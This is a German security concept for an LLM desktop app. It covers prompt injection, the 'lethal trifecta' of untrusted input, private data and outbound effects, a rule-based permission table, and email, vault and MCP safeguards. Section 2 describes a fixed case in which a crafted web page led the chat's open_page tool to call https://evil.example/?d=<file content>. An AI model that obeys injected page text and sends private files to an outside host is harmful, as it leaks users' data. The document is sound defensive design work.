# Sicherheitskonzept: Prompt Injection

_Status: **aus dem Implementierungsplan abgeleitet**, weil das Original beim Start nicht vorlag (02.11.2026 referenziert, 04.11.2026 geschrieben). Bitte gegen das Original prüfen und bei Abweichungen ersetzen; der Code folgt dann dem Original. Die Abschnittsnummern entsprechen den Verweisen im Plan._

## 1. Bedrohung

Ein Sprachmodell kann Anweisungen und Daten nicht zuverlässig trennen. Jeder Text, den es liest (Webseite, PDF, importierte Quelle, Skill, Dokument von anderen), kann es steuern. Filter helfen nicht zuverlässig. Deshalb entsteht Schutz durch **Regeln im Code**, die unabhängig davon greifen, was das Modell „will“.

## 2. Das tödliche Dreieck

Schaden entsteht erst, wenn ein Lauf **alle drei** hat:

- **A – Fremdes:** Er hat Inhalte gelesen, die nicht vom Nutzer stammen.
- **B – Sensibles:** Er hat private Daten gelesen (Persona-Dateien, Gedächtnis).
- **C – Wirkung:** Er kann nach außen senden oder Daten zerstören.

Beispiel von heute (behoben in Phase S): Ein Chat mit Persona-Dateien und Websuche liest eine präparierte Seite, und `open_page` ruft `https://evil.example/?d=<Dateiinhalt>` auf.

## 3. Grundsätze

1. Die Registry entscheidet, nicht das Modell und nicht der Prompt.
2. Jede Action deklariert `readsUntrusted` (A), `sensitive` (B) und `effect` (C). Ohne diese Angaben lässt sie sich nicht registrieren.
3. API-Schlüssel erscheinen nie in Ergebnissen, Protokoll oder Fehlermeldungen.
4. Keine Netzwerkports. Nur ein Unix-Socket, Rechte 0600, Peer-UID-Prüfung, Token.

## 4. Regeln

### 4.1 Herkunft

Dokumente haben eine Herkunft: `eigen` (vom Nutzer), `intern` (von der App oder einem lokalen Modell ohne fremde Eingaben erzeugt), `fremd` (Web, Import, MCP-Client, Lauf mit A).

- **Lesen** eines `fremd`-Inhalts setzt A im Lauf.
- **Schreiben** aus einem Lauf mit A markiert das Ziel als `fremd` (Ansteckung).
- **„Als geprüft bestätigen“** geht nur einzeln durch den Menschen (Kanal `ui` oder Freigabedialog), nie pauschal je Quelle.
- Gespeichert wird die Herkunft im YAML-Kopf des Dokuments (`herkunft:`). Fehlt sie, gilt `eigen`: Bestehende Dokumente stammen vom Nutzer. Eine Herkunft je Block ist vorgesehen, aber flüchtig: Die Ansteckung wirkt derzeit je Dokument, was strenger ist.

### 4.2 Entscheidungsregel („Rule of Two“)

Ein Lauf hat einen Zustand aus A und B. Für eine Action gilt:

- `A' = Lauf.A ∨ Kanal ist MCP ∨ Action.readsUntrusted`
- `B' = Lauf.B ∨ Action.sensitive`
- `C = effect ∈ {outbound, destructive}`

Die Regeln gelten in dieser Reihenfolge, die erste passende entscheidet:

| # | Bedingung | Entscheidung |
|---|---|---|
| 1 | Kanal `ui` | erlauben |
| 2 | Kanal `mcp` und `Action.sensitive` | **verweigern** |
| 3 | `A' ∧ B' ∧ C` | fragen (Dreieck) |
| 4 | `effect = outbound ∧ (A' ∨ B')` | fragen |
| 5 | `effect = destructive ∧ A'` | fragen |
| 6 | `Action.sensitive ∧ A'` | fragen (Dreieck würde sich schließen) |
| 7 | sonst | Freigabestufe aus Kanal × Art |

Freigabestufen (änderbar, außer dass Art D nie ohne Prüfung läuft):

| Kanal | lesen | schreiben | destruktiv |
|---|---|---|---|
| `ui` | erlauben | erlauben | erlauben |
| `cli` | erlauben | erlauben | fragen |
| `mcp` | erlauben | erlauben | fragen |
| `chat` | erlauben | fragen | fragen |

Ist kein Mensch erreichbar (Dialog nicht möglich), bedeutet „fragen“ **verweigern**. Der Dialog zeigt Action, Ziel, gekürzte Daten und den **Grund**.

### 4.3 Läufe

Ein Lauf ist eine Folge zusammengehöriger Actions mit gemeinsamem A/B-Zustand: `--run <id>` bzw. `LLMD_RUN` im Terminal, eine `llmd mcp`-Sitzung, ein Chat. Ohne Kennung ist jeder Aufruf ein eigener Lauf.

### 4.4 Fremdes im internen Chat

Ergebnisse mit fremden Inhalten kommen eingerahmt mit zufälliger Kennung zum Modell (`<fremd-a1b2c3>…</fremd-a1b2c3>`). Das ist nur eine Hilfe, kein Schutz; den Schutz leistet 4.2. Der Chat darf sich nicht selbst Nachrichten schicken (Rekursionsschutz).

**Verknüpfungen:** Was die Person mit einem Chat verknüpft, darf er ohne Rückfrage lesen und ändern. Das ersetzt nur Regel 7 (Stufe „erlauben“), die Regeln 2 bis 6 und die Prüfung von Art D gelten weiter. Die Registry prüft jeden Aufruf gegen die Verknüpfungen im Augenblick des Aufrufs: Alle genannten Inhalte müssen verknüpft sein, ein Titel zählt nur, wenn er nichts anderes meinen kann. Werkzeuge, die der Chat nur wegen einer Verknüpfung hat, lehnen anderes ab. Verknüpfungen anlegen und lösen kann nur die Person.

**Werkzeugmodus:** AUTO ist ein Blankoschein für Regel 7, sonst für nichts: Die Regeln 2 bis 6, `needsConsent` einer Action und die Rückfrage bei privaten Daten der Art D gelten weiter. SELEKTIV wird bei jedem Aufruf gegen den Stand von jetzt geprüft (`ChatActionTools.execute`). Antwortet ein Modell außerhalb dieses Macs (CometAPI), zählt AUTO als AUS, auch wenn die Quelle erst während der Antwort wechselt. Den Modus ändert nur die Person.

**Grounding:** Was die App nachschlägt, setzt A im Lauf des Chats, bevor das Modell es sieht. Adressen kommen nur aus den Suchergebnissen, nie vom Modell. Für die Suchbegriffe gilt dieselbe Prüfung wie für die Websuche des Modells (`webToolRefusal`): Mit Privatem im Chat sieht die Person sie vorher. `chat.send`/`chat.ask` mit `grounding` fragt, wenn der aufrufende Lauf A oder B gesetzt hat.

### 4.5 Finanz- und Mailsperre bei CometAPI

CometAPI ist die einzige Quelle außerhalb dieses Macs. Solange sie gewählt ist, erreicht nichts aus dem FinanceStudio und nichts aus dem E-Mail-Modul ein Modell, egal was eingestellt oder freigegeben ist (`FinanceFirewall`, gesperrte Module `finance` und `email`). Wo unten „Finanz…“ steht, gilt dasselbe für Mails:

- **Registry**: Für Chat und Agent werden `finance.*` und `email.*` abgelehnt, ebenso Aufrufe, die einen Chat mit solchen Ergebnissen nennen oder einen Pfad in, gleich oder über `Finanzen/` oder `E-Mail/`. Die Prüfung steht vor Freigabe und Vorabprüfung. Ein Lauf, dessen Antwort an CometAPI geht, bleibt gesperrt, auch wenn die Quelle währenddessen umgestellt wird (`RunState.modelIsRemote`).
- **Werkzeuge**: Die Finanz-Werkzeuge werden gar nicht erst angeboten.
- **Chats**: Ein Chat mit Finanzergebnissen (erledigter `finance.*`-Schritt im Verlauf) geht nicht an CometAPI, auch nicht für Gliederung und Folgefragen. Ein Lauf von AgentSteps, dessen Plan das FinanceStudio benutzt, ebenfalls nicht.
- **Gedächtnis**: Chats mit Finanzergebnissen kommen nie ins Gedächtnis; ältere Erinnerungen aus ihnen gehen nicht in Prompts und nicht an `memory.list`.
- **Studio und Bildschirm**: Die KI-Kategorisierung der Buchungen verweigert CometAPI; „Bildschirm betrachten“ verweigert, solange FinanceStudio oder sein Modul im Power-Zugriff zu sehen ist.
- **Client**: Als letzte Tür lehnt `LLMClient` jede Anfrage an CometAPI ab, die ein Werkzeug `finance_*` oder `email_*` anbietet oder einen solchen Aufruf enthält.

Grenze: Text, den eine Person oder ein Programm über MCP selbst aus dem FinanceStudio kopiert und in einen Chat schreibt, kann die App nicht als Finanzdaten erkennen.

### 4.6 Tresor (verschlüsselte Bibliothek)

- Das Passwort eines Tresors geht nur durch die Passwortdialoge der App (`VaultPrompt`). Keine Action, kein `llmd`-Befehl, kein MCP-Werkzeug und kein Modell nimmt es entgegen oder gibt es aus; `library.open` auf einen Tresor öffnet den Dialog in der App.
- Die Passphrase des Images ist aus dem Passwort abgeleitet (PBKDF2-HMAC-SHA256, 600 000 Runden, 32 Byte Salz je Tresor) und geht an `hdiutil` über die Standardeingabe, nie als Argument (die Prozessliste ist für andere sichtbar) und nie in Fehlermeldungen oder Protokolle. Sie bleibt nur im Speicher, solange der Tresor offen ist.
- Das Image ist nur während der Sitzung eingebunden, unter dem temporären Ordner des Benutzers (Rechte 0700), mit `-nobrowse` und ohne Spotlight-Index. Schließen, Wechseln und Beenden hängen es aus; lässt es sich nicht wieder einbinden, öffnet die App eine andere Bibliothek, damit keine Daten unverschlüsselt an der Stelle des Images landen.
- Verschlüsseln legt das Original erst in den Papierkorb, wenn die Kopie im Tresor Datei für Datei geprüft ist.

### 4.7 E-Mail

- Empfangene Mails sind fremd und privat (A und B). `email.mails.list` und `email.mail.read` fragen außerhalb der Oberfläche jedes Mal und sind über MCP gesperrt. `email.fetch` gibt nur Anzahl und IDs zurück, und Mails werden nur über ihre ID angesprochen, nie über einen Betreff, den ein Fremder geschrieben hat.
- `email.send`, `email.reply` und `email.draft.send` wirken nach außen (C) und verlangen **auf jedem Kanal, auch in der Oberfläche, immer** eine Freigabe (`ActionPreflight.needsConsent`), auch bei einer Stufe „erlauben“ oder einem Chat, der alles darf. Keine Einstellung schaltet das ab. Der Dialog, und bei AgentSteps der Eingang des Laufs, zeigt Absender, alle Empfänger mit Bcc, Betreff, Anhänge und den ganzen Text.
- Die Regel steht zusätzlich dort, wo gesendet wird: `EmailCenter.send` nimmt nur eine Mail mit `EmailSendPermit`. Den stellt allein `EmailSendGate` aus, entweder für die Zustimmung zu genau diesem Aufruf oder beim Klick der Person auf „Senden“ im Editor. Der Fingerabdruck umfasst Absender, alle Empfänger, Betreff, Text und Anhänge; eine danach geänderte Mail geht nicht hinaus.
- Agenten dürfen Entwürfe schreiben. Sie sind im Postfach als solche gekennzeichnet und verlassen den Mac nur auf den beiden genannten Wegen. Einen Entwurf, den die Person gerade offen hat, kann keine Action ändern oder senden. `email.reply` liest die Original-Mail mit und ist A, B und C zugleich.
- App-Passwörter und Refresh-Tokens gehen nur durch die Anmeldedialoge der App in den Schlüsselbund. Keine Action nimmt sie an oder gibt sie aus. Fehlermeldungen geben nur die Antwort des Servers wieder, und Server wiederholen kein Login.
- Kopfzeilen: Adressen mit Leerraum, Steuerzeichen oder `<>()[],;:"\` sind ungültig, Empfänger mit Zeilenumbruch ein Fehler. Namen und Betreff verlieren ihre Zeilenenden. Message-IDs aus fremden Mails werden nur als `<…>` ohne Leerraum übernommen, Passwörter mit Steuerzeichen nie an IMAP geschickt.
- Das Modell bekommt HTML-Mails nur als Text. Für die Person zeigt sie eine Web-Ansicht ohne JavaScript, deren Content-Security-Policy und WebKit-Regeln jede Adresse von außen sperren. Bilder lädt sie erst auf Wunsch (nur https), Links zeigen vor dem Öffnen ihre Adresse, gesicherte Anhänge tragen das Quarantäne-Merkmal.
- Apple Mail bekommt Werte nie als Teil eines Skripts, sondern aus einer Datei, die nur der eigene Benutzer lesen kann: Ein Betreff kann kein Befehl werden, und keine Mail steht in der Prozessliste.
- Beim Anbieter bleibt alles ungelesen und unverändert (`EXAMINE`, `BODY.PEEK`).
- Abgeholte Mails kommen nicht in den Git-Verlauf der Bibliothek (`/E-Mail/*/Mails/`), damit kein `git.push` sie mitnimmt.

## 5. MCP

- Der MCP-Client gilt als `fremd`: A ist immer gesetzt.
- Sensible Gruppen (B: `memory.*`, `persona.files.*`, Mails lesen und beantworten) sind gesperrt.
- `outbound` nur nach Freigabe.

## 6. Angriffssammlung

`Tests/LLMDesignerTests/Security/` enthält präparierte Webseiten, PDFs, Dokumente und Skills mit eingebetteten Anweisungen sowie Szenariotests. Ziel: 0 erfolgreiche A+B+C-Abflüsse, geblockt **von der Registry**.

## 7. Ausgangskontrolle

Export schreibt ohne Rückfrage nur in den Exportordner. Andere Pfade brauchen eine Freigabe. Web-Ansichten (Folien-Designs, Mermaid) laden keine externen Ressourcen (`WKContentRuleList`); Folien-Designs laufen zudem ohne JavaScript, ihr CSS kann den `<style>`-Block nicht verlassen. Dateien, deren Pfad ein Modell oder Programm nennt (Chat, MCP, Agent), kommen erst nach einer Freigabe in die Bibliothek. Formeln, die Dateien lesen oder Befehle zusammenbauen könnten, gehen nicht an die LaTeX-Engine, sondern werden als Code gesetzt (`LaTeXSafety`).
